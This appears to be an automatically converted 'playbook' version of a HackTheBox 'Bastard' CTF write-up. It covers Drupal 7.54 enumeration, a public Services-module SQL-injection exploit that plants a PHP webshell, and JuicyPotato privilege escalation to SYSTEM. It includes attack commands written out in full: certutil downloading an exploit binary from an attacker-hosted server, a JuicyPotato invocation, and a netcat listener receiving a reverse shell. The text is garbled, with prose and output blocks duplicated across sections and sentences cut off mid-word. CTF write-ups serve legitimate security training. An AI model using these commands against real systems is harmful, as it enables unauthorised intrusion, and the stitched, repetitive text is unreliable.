# Bastard

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-77A4DCB3A8CC643A`
> Repository: siunam321/CTF-Writeups
> Original path: HackTheBox/Bastard/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HackTheBox/Bastard/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this HackTheBox Bastard machine, you'll learn: Exploiting Drupal 7.x Module Services RCE, privilege escalation via SeImpersonatePrivilege, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this HackTheBox Bastard machine, you'll learn: Exploiting Drupal 7.x Module Services RCE, privilege escalation via SeImpersonatePrivilege, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Bastard and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Service Enumeration
- HTTP on TCP port 80
- Initial Foothold
- Initial Foothold (command 2)

## Tools

nmap, gobuster, curl, netcat, python, file, radare2

## Phases

### enumeration: Service Enumeration

As usual, scan the machine for open ports via rustscan and nmap! Rustscan: nmap UDP scan: According to rustscan and nmap result, we have 3 ports are opened:

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|15:22:03(HKT)]
└> export RHOSTS={target_ip}          
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|15:22:04(HKT)]
└> rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN scanning/rustscan.txt
[...]
PORT      STATE SERVICE REASON  VERSION
80/tcp    open  http    syn-ack Microsoft IIS httpd 7.5
| http-methods: 
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
| http-robots.txt: 36 disallowed entries 
| /includes/ /misc/ /modules/ /profiles/ /scripts/ 
| /themes/ /CHANGELOG.txt /cron.php /INSTALL.mysql.txt 
| /INSTALL.pgsql.txt /INSTALL.sqlite.txt /install.php /INSTALL.txt 
| /LICENSE.txt /MAINTAINERS.txt /update.php /UPGRADE.txt /xmlrpc.php 
| /admin/ /comment/reply/ /filter/tips/ /node/add/ /search/ 
| /user/register/ /user/password/ /user/login/ /user/logout/ /?q=admin/ 
| /?q=comment/reply/ /?q=filter/tips/ /?q=node/add/ /?q=search/ 
|_/?q=user/passwo
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|15:22:34(HKT)]
└> sudo nmap -sU $RHOSTS -oN scanning/nmap-udp-top1000.txt 
[...]
Not shown: 1000 open|filtered udp ports (no-response)

### analysis: HTTP on TCP port 80

Adding a new host to /etc/hosts: Home page: In here, we can see that the web application is using Drupal, which is an open source CMS (Content Management System).

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|15:23:17(HKT)]
└> echo "$RHOSTS bastard.htb" | sudo tee -a /etc/hosts
{target_ip} bastard.htb
```

### exploitation: Initial Foothold

According to the /robots.txt in nmap's scripting scan, there's a /CHANGELOG.txt disallow entry: We can confirmed that the Drupal version on the web application is 7.54. Hence, we can find public exploits for that version in searchsploit: Looks like version 7.x is vulnerable to Remote Code Execution (RCE). Let's mirror 41564.php: 41564.php: By reading the exploit code, it's not malicious to us, and trying to exploit SQL injection vulnerability to upload a PHP webshell. For more details about this

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|15:37:16(HKT)]
└> searchsploit -m 41564
  Exploit: Drupal 7.x Module Services - Remote Code Execution
      URL: https://www.exploit-db.com/exploits/41564
     Path: /usr/share/exploitdb/exploits/php/webapps/41564.php
    Codes: N/A
 Verified: True
File Type: C++ source, ASCII text
Copied to: /home/siunam/ctf/htb/Machines/Bastard/41564.php
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|15:34:55(HKT)]
└> curl http://bastard.htb/CHANGELOG.txt

Drupal 7.54, 2017-02-01
-----------------------
[...]
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|15:36:03(HKT)]
└> searchsploit drupal 7.x 
--------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                       |  Path
--------------------------------------------------------------------- ---------------------------------
Drupal 7.x Module Services - Remote Code Execution                   | php/webapps/41564.php
[...]
...
[...]
# Drupal Services Module Remote Code Execution Exploit
# https://www.ambionics.io/blog/drupal-services-module-rce
# cf
#
# Three stages:
# 1. Use the SQL Injection to get the contents of the cache for current endpoint
#    along with admin credentials and hash
# 2. Alter the cache to allow us to write a file and do so
# 3. Restore the cache
#
[...]
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|15:47:31(HKT)]
└> httpx http://bastard.htb/rest_endpoint
HTTP/1.1 404 Not Found
[...]
...
┌[siunam♥Mercury]-(~/ctf/h

### exploitation: Initial Foothold (command 2)

According to the /robots.txt in nmap's scripting scan, there's a /CHANGELOG.txt disallow entry: We can confirmed that the Drupal version on the web application is 7.54. Hence, we can find public exploits for that version in searchsploit: Looks like version 7.x is vulnerable to Remote Code Execution (RCE). Let's mirror 41564.php: 41564.php: By reading the exploit code, it's not malicious to us, and trying to exploit SQL injection vulnerability to upload a PHP webshell. For more details about this

```php
$endpoint_path = '/rest_endpoint';
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|15:34:55(HKT)]
└> curl http://bastard.htb/CHANGELOG.txt

Drupal 7.54, 2017-02-01
-----------------------
[...]
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|15:36:03(HKT)]
└> searchsploit drupal 7.x 
--------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                       |  Path
--------------------------------------------------------------------- ---------------------------------
Drupal 7.x Module Services - Remote Code Execution                   | php/webapps/41564.php
[...]
...
[...]
# Drupal Services Module Remote Code Execution Exploit
# https://www.ambionics.io/blog/drupal-services-module-rce
# cf
#
# Three stages:
# 1. Use the SQL Injection to get the contents of the cache for current endpoint
#    along with admin credentials and hash
# 2. Alter the cache to allow us to write a file and do so
# 3. Restore the cache
#
[...]
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|15:47:31(HKT)]
└> httpx http://bastard.htb/rest_endpoint
HTTP/1.1 404 Not Found
[...]
...
┌[siunam♥Mercury]-(~/ctf/h

### exploitation: Initial Foothold (command 3)

According to the /robots.txt in nmap's scripting scan, there's a /CHANGELOG.txt disallow entry: We can confirmed that the Drupal version on the web application is 7.54. Hence, we can find public exploits for that version in searchsploit: Looks like version 7.x is vulnerable to Remote Code Execution (RCE). Let's mirror 41564.php: 41564.php: By reading the exploit code, it's not malicious to us, and trying to exploit SQL injection vulnerability to upload a PHP webshell. For more details about this

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|16:05:14(HKT)]
└> curl http://bastard.htb/rest
Services Endpoint "rest_endpoint" has been setup successfully.
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|15:34:55(HKT)]
└> curl http://bastard.htb/CHANGELOG.txt

Drupal 7.54, 2017-02-01
-----------------------
[...]
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|15:36:03(HKT)]
└> searchsploit drupal 7.x 
--------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                       |  Path
--------------------------------------------------------------------- ---------------------------------
Drupal 7.x Module Services - Remote Code Execution                   | php/webapps/41564.php
[...]
...
[...]
# Drupal Services Module Remote Code Execution Exploit
# https://www.ambionics.io/blog/drupal-services-module-rce
# cf
#
# Three stages:
# 1. Use the SQL Injection to get the contents of the cache for current endpoint
#    along with admin credentials and hash
# 2. Alter the cache to allow us to write a file and do so
# 3. Restore the cache
#
[...]
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|15:47:31(HKT)]
└> httpx http://bastard.htb/rest_endpoint
HTTP/1.1 404 Not Found
[...]
...
┌[siunam♥Mercury]-(~/ctf/h

### analysis: NT AUTHORITY\IUSR to NT AUTHORITY\SYSTEM

System information: Windows version: Windows Server 2008 R2 Build 7600 This version is quite old, maybe we can leverage Kernel Exploits (KE) to escalate our privilege to SYSTEM. nt authority\iusr user privilege: As expected, since nt authority\iusr is a service account (AppPool), it should have SeImpersonatePrivilege. Armed with above information, we can use "Potato" like exploit that abuses SeImpersonatePrivilege to escalate our service account's privilege to SYSTEM. Since the the Windows versi

```bash
PS C:\Users\dimitris\Desktop> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name          Description                               State
======================= ========================================= =======
SeChangeNotifyPrivilege Bypass traverse checking                  Enabled
SeImpersonatePrivilege  Impersonate a client after authentication Enabled
SeCreateGlobalPrivilege Create global objects                     Enabled
```

**Expected:** PS C:\Users\dimitris\Desktop> systeminfo

Host Name:                 BASTARD
OS Name:                   Microsoft Windows Server 2008 R2 Datacenter 
OS Version:                6.1.7600 N/A Build 7600
[...]
System Type:               x64-based PC
...
PS C:\inetpub\drupal-7.54> certutil -urlcache -split -f http://{target_ip}/JuicyPotato.exe
[...]
PS C:\inetpub\drupal-7.54> .\JuicyPotato.exe
JuicyPotato v0.1 

Mandatory args: 
-t createprocess call:  CreateProcessWithTokenW,  CreateProcessAsUser,  try both
-p : program to launch
-l : COM server listen port
[...]
...
PS C:\inetpub\drupal-7.54> .\JuicyPotato.exe -l 1337 -c "{C49E32C6-BC8B-11d2-85D4-00105A1F8304}" -p c:\windows\system32\cmd.exe -a "/c whoami" -t *
Testing {C49E32C6-BC8B-11d2-85D4-00105A1F8304} 1337
....
[+] authresult 0
{C49E32C6-BC8B-11d2-85D4-00105A1F8304};NT AUTHORITY\SYSTEM

[+] CreateProcessWithTokenW OK
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|17:23:44(HKT)]
└> rlwrap -cAr nc -lvnp 53 
listening on [any] 53 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 49655
Microsoft Windows [Version 6.1.7600]
Copyright (c) 2009 Microsoft Corporation.  All rights reserved.

### analysis: NT AUTHORITY\IUSR to NT AUTHORITY\SYSTEM (command 2)

System information: Windows version: Windows Server 2008 R2 Build 7600 This version is quite old, maybe we can leverage Kernel Exploits (KE) to escalate our privilege to SYSTEM. nt authority\iusr user privilege: As expected, since nt authority\iusr is a service account (AppPool), it should have SeImpersonatePrivilege. Armed with above information, we can use "Potato" like exploit that abuses SeImpersonatePrivilege to escalate our service account's privilege to SYSTEM. Since the the Windows versi

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|17:03:01(HKT)]
└> file /opt/juicy-potato/JuicyPotato.exe
/opt/juicy-potato/JuicyPotato.exe: PE32+ executable (console) x86-64, for MS Windows, 7 sections
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|17:03:12(HKT)]
└> python3 -m http.server -d /opt/juicy-potato/ 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```

**Expected:** PS C:\Users\dimitris\Desktop> systeminfo

Host Name:                 BASTARD
OS Name:                   Microsoft Windows Server 2008 R2 Datacenter 
OS Version:                6.1.7600 N/A Build 7600
[...]
System Type:               x64-based PC
...
PS C:\inetpub\drupal-7.54> certutil -urlcache -split -f http://{target_ip}/JuicyPotato.exe
[...]
PS C:\inetpub\drupal-7.54> .\JuicyPotato.exe
JuicyPotato v0.1 

Mandatory args: 
-t createprocess call:  CreateProcessWithTokenW,  CreateProcessAsUser,  try both
-p : program to launch
-l : COM server listen port
[...]
...
PS C:\inetpub\drupal-7.54> .\JuicyPotato.exe -l 1337 -c "{C49E32C6-BC8B-11d2-85D4-00105A1F8304}" -p c:\windows\system32\cmd.exe -a "/c whoami" -t *
Testing {C49E32C6-BC8B-11d2-85D4-00105A1F8304} 1337
....
[+] authresult 0
{C49E32C6-BC8B-11d2-85D4-00105A1F8304};NT AUTHORITY\SYSTEM

[+] CreateProcessWithTokenW OK
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|17:23:44(HKT)]
└> rlwrap -cAr nc -lvnp 53 
listening on [any] 53 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 49655
Microsoft Windows [Version 6.1.7600]
Copyright (c) 2009 Microsoft Corporation.  All rights reserved.

### analysis: NT AUTHORITY\IUSR to NT AUTHORITY\SYSTEM (command 3)

System information: Windows version: Windows Server 2008 R2 Build 7600 This version is quite old, maybe we can leverage Kernel Exploits (KE) to escalate our privilege to SYSTEM. nt authority\iusr user privilege: As expected, since nt authority\iusr is a service account (AppPool), it should have SeImpersonatePrivilege. Armed with above information, we can use "Potato" like exploit that abuses SeImpersonatePrivilege to escalate our service account's privilege to SYSTEM. Since the the Windows versi

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|17:07:03(HKT)]
└> rlwrap -cAr nc -lvnp 53
listening on [any] 53 ...
```

**Expected:** PS C:\Users\dimitris\Desktop> systeminfo

Host Name:                 BASTARD
OS Name:                   Microsoft Windows Server 2008 R2 Datacenter 
OS Version:                6.1.7600 N/A Build 7600
[...]
System Type:               x64-based PC
...
PS C:\inetpub\drupal-7.54> certutil -urlcache -split -f http://{target_ip}/JuicyPotato.exe
[...]
PS C:\inetpub\drupal-7.54> .\JuicyPotato.exe
JuicyPotato v0.1 

Mandatory args: 
-t createprocess call:  CreateProcessWithTokenW,  CreateProcessAsUser,  try both
-p : program to launch
-l : COM server listen port
[...]
...
PS C:\inetpub\drupal-7.54> .\JuicyPotato.exe -l 1337 -c "{C49E32C6-BC8B-11d2-85D4-00105A1F8304}" -p c:\windows\system32\cmd.exe -a "/c whoami" -t *
Testing {C49E32C6-BC8B-11d2-85D4-00105A1F8304} 1337
....
[+] authresult 0
{C49E32C6-BC8B-11d2-85D4-00105A1F8304};NT AUTHORITY\SYSTEM

[+] CreateProcessWithTokenW OK
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|17:23:44(HKT)]
└> rlwrap -cAr nc -lvnp 53 
listening on [any] 53 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 49655
Microsoft Windows [Version 6.1.7600]
Copyright (c) 2009 Microsoft Corporation.  All rights reserved.

### analysis: Rooted

root.txt:

**Expected:** C:\Users\Administrator\Desktop>type root.txt
{Redacted}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HackTheBox/Bastard/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HackTheBox/Bastard/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
